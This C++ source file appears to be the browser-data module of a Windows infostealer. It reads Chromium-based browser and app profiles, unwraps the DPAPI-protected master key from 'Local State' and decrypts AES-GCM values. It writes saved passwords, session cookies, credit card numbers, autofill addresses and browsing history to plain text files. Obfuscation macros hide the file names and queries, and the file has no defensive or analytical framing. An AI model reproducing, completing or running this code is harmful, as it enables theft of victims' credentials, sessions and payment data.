#include "chromium_extract.h"
#include "crypto.h"
#include "file_utils.h"
#include "report_writer.h"
#include "sqlite_util.h"

#include <algorithm>
#include <cwctype>
#include <cstring>
#include <string>
#include <vector>

namespace {

std::string sanitize(std::string value) {
    for (char& ch : value) {
        if (ch == '\r' || ch == '\n' || ch == '\t') ch = ' ';
    }
    return value;
}

std::string text_value(const SqliteValue& value) {
    if (value.type == SqliteValueType::Text) return value.text;
    if (value.type == SqliteValueType::Integer) {
        return std::to_string(value.integer);
    }
    return {};
}

std::wstring display_name(std::wstring value) {
    for (wchar_t& ch : value) {
        if (ch == L'_') ch = L' ';
    }
    return value;
}

std::string json_string(const std::string& json, const std::string& key) {
    const std::string marker = "\"" + key + "\"";
    size_t position = json.find(marker);
    if (position == std::string::npos) return {};
    position = json.find(':', position + marker.size());
    if (position == std::string::npos) return {};
    position = json.find('"', position + 1);
    if (position == std::string::npos) return {};

    std::string result;
    bool escaped = false;
    for (++position; position < json.size(); ++position) {
        const char ch = json[position];
        if (escaped) {
            switch (ch) {
                case '"': result.push_back('"'); break;
                case '\\': result.push_back('\\'); break;
                case '/': result.push_back('/'); break;
                default: result.push_back(ch); break;
            }
            escaped = false;
        } else if (ch == '\\') {
            escaped = true;
        } else if (ch == '"') {
            break;
        } else {
            result.push_back(ch);
        }
    }
    return result;
}

std::vector<BYTE> load_master_key(const std::wstring& profile_dir) {
    std::vector<BYTE> local_state;
    if (!read_all_bytes(join_path(profile_dir, XOBFW(L"Local State")),
                        local_state)) {
        return {};
    }
    const std::string json(local_state.begin(), local_state.end());
    const std::string encoded = json_string(json, "encrypted_key");
    std::vector<BYTE> wrapped = b64_decode(encoded);
    if (wrapped.size() <= 5 ||
        std::memcmp(wrapped.data(), "DPAPI", 5) != 0) {
        return {};
    }

    std::vector<BYTE> unprotect_input(wrapped.begin() + 5, wrapped.end());
    std::vector<BYTE> key;
    return dpapi_decrypt(unprotect_input, key) ? key : std::vector<BYTE>();
}

bool decrypt_chromium_value(const std::vector<BYTE>& encrypted,
                            const std::vector<BYTE>& key,
                            std::string& plain,
                            bool& unresolved) {
    plain.clear();
    unresolved = false;
    if (encrypted.empty()) return false;

    if (encrypted.size() >= 3 &&
        ((encrypted[0] == 'v' && encrypted[1] == '1' &&
          (encrypted[2] == '0' || encrypted[2] == '1')) ||
         (encrypted[0] == 'v' && encrypted[1] == '2' &&
          encrypted[2] == '0'))) {
        if (encrypted[1] == '2') {
            unresolved = true;
            return false;
        }
        if (key.empty() || encrypted.size() < 31) {
            unresolved = true;
            return false;
        }

        const std::vector<BYTE> nonce(encrypted.begin() + 3,
                                      encrypted.begin() + 15);
        const std::vector<BYTE> tag(encrypted.end() - 16,
                                    encrypted.end());
        const std::vector<BYTE> ciphertext(encrypted.begin() + 15,
                                           encrypted.end() - 16);
        std::vector<BYTE> decrypted;
        if (!aes_gcm_decrypt(key, nonce, ciphertext, tag, decrypted)) {
            unresolved = true;
            return false;
        }
        plain.assign(decrypted.begin(), decrypted.end());
        return true;
    }

    std::vector<BYTE> decrypted;
    if (dpapi_decrypt(encrypted, decrypted)) {
        plain.assign(decrypted.begin(), decrypted.end());
        return true;
    }
    unresolved = true;
    return false;
}

std::vector<std::wstring> child_directories(const std::wstring& root) {
    std::vector<std::wstring> children;
    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(join_path(root, L"*").c_str(), &data);
    if (find == INVALID_HANDLE_VALUE) return children;
    do {
        if (wcscmp(data.cFileName, L".") == 0 ||
            wcscmp(data.cFileName, L"..") == 0 ||
            !(data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ||
            (data.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)) {
            continue;
        }
        children.push_back(data.cFileName);
    } while (FindNextFileW(find, &data));
    FindClose(find);
    return children;
}

std::wstring normalized_name(const std::wstring& value) {
    std::wstring result;
    for (wchar_t ch : value) {
        if (std::iswalnum(ch)) {
            result.push_back(static_cast<wchar_t>(std::towlower(ch)));
        }
    }
    return result;
}

bool helper_artifact_exists(const std::wstring& source_dir,
                            const std::wstring& browser_name,
                            const std::wstring& profile_name,
                            const wchar_t* file_name) {
    const std::wstring wanted =
        normalized_name(display_name(browser_name));
    for (const std::wstring& directory : child_directories(source_dir)) {
        if (normalized_name(directory) != wanted) continue;
        const std::wstring artifact = join_path(
            join_path(join_path(source_dir, directory),
                      display_name(profile_name)),
            file_name);
        return file_exists(artifact) && file_size_bytes(artifact) > 2;
    }
    return false;
}

void extract_cookies(const std::wstring& database,
                     const std::string& label,
                     const std::vector<BYTE>& key,
                     ReportWriter& writer,
                     ChromiumDatabaseStats& stats) {
    query_sqlite(
        database,
        OBF("SELECT host_key,name,path,value,encrypted_value,expires_utc,"
        "is_secure,is_httponly FROM cookies"),
        [&](const SqliteRow& row) {
            if (row.size() < 8) return true;
            const std::string host = text_value(row[0]);
            const std::string name = text_value(row[1]);
            if (host.empty() || name.empty()) return true;

            std::string value = text_value(row[3]);
            if (value.empty() && row[4].type == SqliteValueType::Blob) {
                bool unresolved = false;
                decrypt_chromium_value(row[4].blob, key, value,
                                       unresolved);
                if (unresolved) ++stats.unresolved;
            }
            if (value.empty()) return true;

            if (writer.append(
                    "[" + label + "] " + sanitize(host) + "\t" +
                    sanitize(text_value(row[2])) + "\t" +
                    text_value(row[6]) + "\t" + text_value(row[7]) + "\t" +
                    text_value(row[5]) + "\t" + sanitize(name) + "\t" +
                    sanitize(value))) {
                ++stats.cookies;
            }
            return true;
        });
}

void extract_passwords(const std::wstring& database,
                       const std::string& label,
                       const std::vector<BYTE>& key,
                       ReportWriter& writer,
                       ChromiumDatabaseStats& stats) {
    query_sqlite(
        database,
        "SELECT origin_url,username_value,password_value FROM logins",
        [&](const SqliteRow& row) {
            if (row.size() < 3) return true;
            const std::string origin = text_value(row[0]);
            const std::string username = text_value(row[1]);
            if (origin.empty()) return true;

            std::string password;
            if (row[2].type == SqliteValueType::Blob) {
                bool unresolved = false;
                decrypt_chromium_value(row[2].blob, key, password,
                                       unresolved);
                if (unresolved) ++stats.unresolved;
            }
            if (password.empty()) return true;

            if (writer.append("[" + label + "] " + sanitize(origin) +
                              " | " + sanitize(username) + " | " +
                              sanitize(password))) {
                ++stats.passwords;
            }
            return true;
        });
}

void extract_cards(const std::wstring& database,
                   const std::string& label,
                   const std::vector<BYTE>& key,
                   ReportWriter& writer,
                   ChromiumDatabaseStats& stats) {
    const auto callback = [&](const SqliteRow& row) {
        if (row.size() < 4) return true;
        const std::string name = text_value(row[0]);
        const std::string month = text_value(row[1]);
        const std::string year = text_value(row[2]);

        std::string number = text_value(row[3]);
        if (row[3].type == SqliteValueType::Blob) {
            bool unresolved = false;
            decrypt_chromium_value(row[3].blob, key, number, unresolved);
            if (unresolved) ++stats.unresolved;
        }
        if (number.empty()) return true;

        if (writer.append("[" + label + "] " + sanitize(name) + " | " +
                          sanitize(number) + " | " + month + "/" + year)) {
            ++stats.cards;
        }
        return true;
    };

    if (!query_sqlite(
            database,
            "SELECT name_on_card,expiration_month,expiration_year,"
            "card_number_encrypted FROM credit_cards",
            callback)) {
        query_sqlite(
            database,
            "SELECT name,month,year,number FROM credit_cards",
            callback);
    }
}

void extract_addresses(const std::wstring& database,
                       const std::string& label,
                       ReportWriter& writer,
                       ChromiumDatabaseStats& stats) {
    query_sqlite(
        database,
        "SELECT company_name,street_address,city,state,zipcode,country_code "
        "FROM autofill_profiles",
        [&](const SqliteRow& row) {
            if (row.size() < 6) return true;
            const std::string street = text_value(row[1]);
            if (street.empty()) return true;
            if (writer.append(
                    "[" + label + "] " + sanitize(text_value(row[0])) +
                    " | " + sanitize(street) + " | " +
                    sanitize(text_value(row[2])) + " | " +
                    sanitize(text_value(row[3])) + " | " +
                    sanitize(text_value(row[4])) + " | " +
                    sanitize(text_value(row[5])))) {
                ++stats.addresses;
            }
            return true;
        });
}

void extract_history(const std::wstring& database,
                     const std::string& label,
                     ReportWriter& writer,
                     ChromiumDatabaseStats& stats) {
    query_sqlite(
        database,
        "SELECT url,title,last_visit_time,visit_count FROM urls "
        "WHERE url NOT LIKE 'chrome-extension://%' "
        "ORDER BY last_visit_time DESC LIMIT 2000",
        [&](const SqliteRow& row) {
            if (row.size() < 4) return true;
            const std::string url = text_value(row[0]);
            if (url.empty()) return true;
            if (writer.append(
                    "[" + label + "] " + sanitize(text_value(row[2])) +
                    " | " + text_value(row[3]) + " | " +
                    sanitize(text_value(row[1])) + " | " +
                    sanitize(url))) {
                ++stats.history;
            }
            return true;
        });
}

}  // namespace

ChromiumDatabaseStats extract_chromium_databases(
    const std::wstring& source_dir,
    const std::wstring& out_dir) {
    ChromiumDatabaseStats stats;
    const std::wstring raw_root =
        join_path(join_path(source_dir, L"browser"), L"raw");
    if (!directory_exists(raw_root)) return stats;

    ReportWriter cookie_writer(out_dir, XOBFW(L"cookies.txt"));
    ReportWriter password_writer(out_dir, L"passwords.txt");
    ReportWriter card_writer(out_dir, L"cards.txt");
    ReportWriter address_writer(out_dir, L"addresses.txt");
    ReportWriter history_writer(out_dir, L"chromium_history.txt");

    for (const std::wstring& browser_name : child_directories(raw_root)) {
        const std::wstring browser_root = join_path(raw_root, browser_name);
        for (const std::wstring& profile_name :
             child_directories(browser_root)) {
            const std::wstring profile =
                join_path(browser_root, profile_name);
            if (!file_exists(join_path(profile, L"Preferences")) &&
                !directory_exists(join_path(profile, XOBFW(L"Network"))) &&
                !file_exists(join_path(profile, XOBFW(L"Login Data"))) &&
                !file_exists(join_path(profile, L"History"))) {
                continue;
            }

            ++stats.profiles;
            const std::string label = narrow_utf8(
                display_name(browser_name) + L"/" + display_name(profile_name));
            const std::vector<BYTE> key = load_master_key(profile);

            extract_cookies(
                join_path(join_path(profile, XOBFW(L"Network")), XOBFW(L"Cookies")),
                label, key, cookie_writer, stats);
            extract_passwords(join_path(profile, XOBFW(L"Login Data")), label, key,
                              password_writer, stats);
            if (!helper_artifact_exists(source_dir, browser_name,
                                        profile_name, L"cards.json")) {
                extract_cards(join_path(profile, XOBFW(L"Web Data")), label, key,
                              card_writer, stats);
            }
            extract_addresses(join_path(profile, XOBFW(L"Web Data")), label,
                              address_writer, stats);
            extract_history(join_path(profile, L"History"), label,
                            history_writer, stats);
        }
    }

    const std::wstring apps_root =
        join_path(source_dir, L"apps");
    for (const std::wstring& app_name : child_directories(apps_root)) {
        const std::wstring profile =
            join_path(join_path(apps_root, app_name), L"profile");
        if (!file_exists(join_path(profile, L"Preferences")) &&
            !directory_exists(join_path(profile, XOBFW(L"Network"))) &&
            !file_exists(join_path(profile, XOBFW(L"Login Data"))) &&
            !file_exists(join_path(profile, L"History"))) {
            continue;
        }

        ++stats.profiles;
        const std::string label = narrow_utf8(display_name(app_name));
        const std::vector<BYTE> key = load_master_key(profile);
        extract_cookies(
            join_path(join_path(profile, XOBFW(L"Network")), XOBFW(L"Cookies")),
            label, key, cookie_writer, stats);
        extract_passwords(join_path(profile, XOBFW(L"Login Data")), label, key,
                          password_writer, stats);
        extract_cards(join_path(profile, XOBFW(L"Web Data")), label, key,
                      card_writer, stats);
        extract_addresses(join_path(profile, XOBFW(L"Web Data")), label,
                          address_writer, stats);
        extract_history(join_path(profile, L"History"), label,
                        history_writer, stats);
    }
    return stats;
}
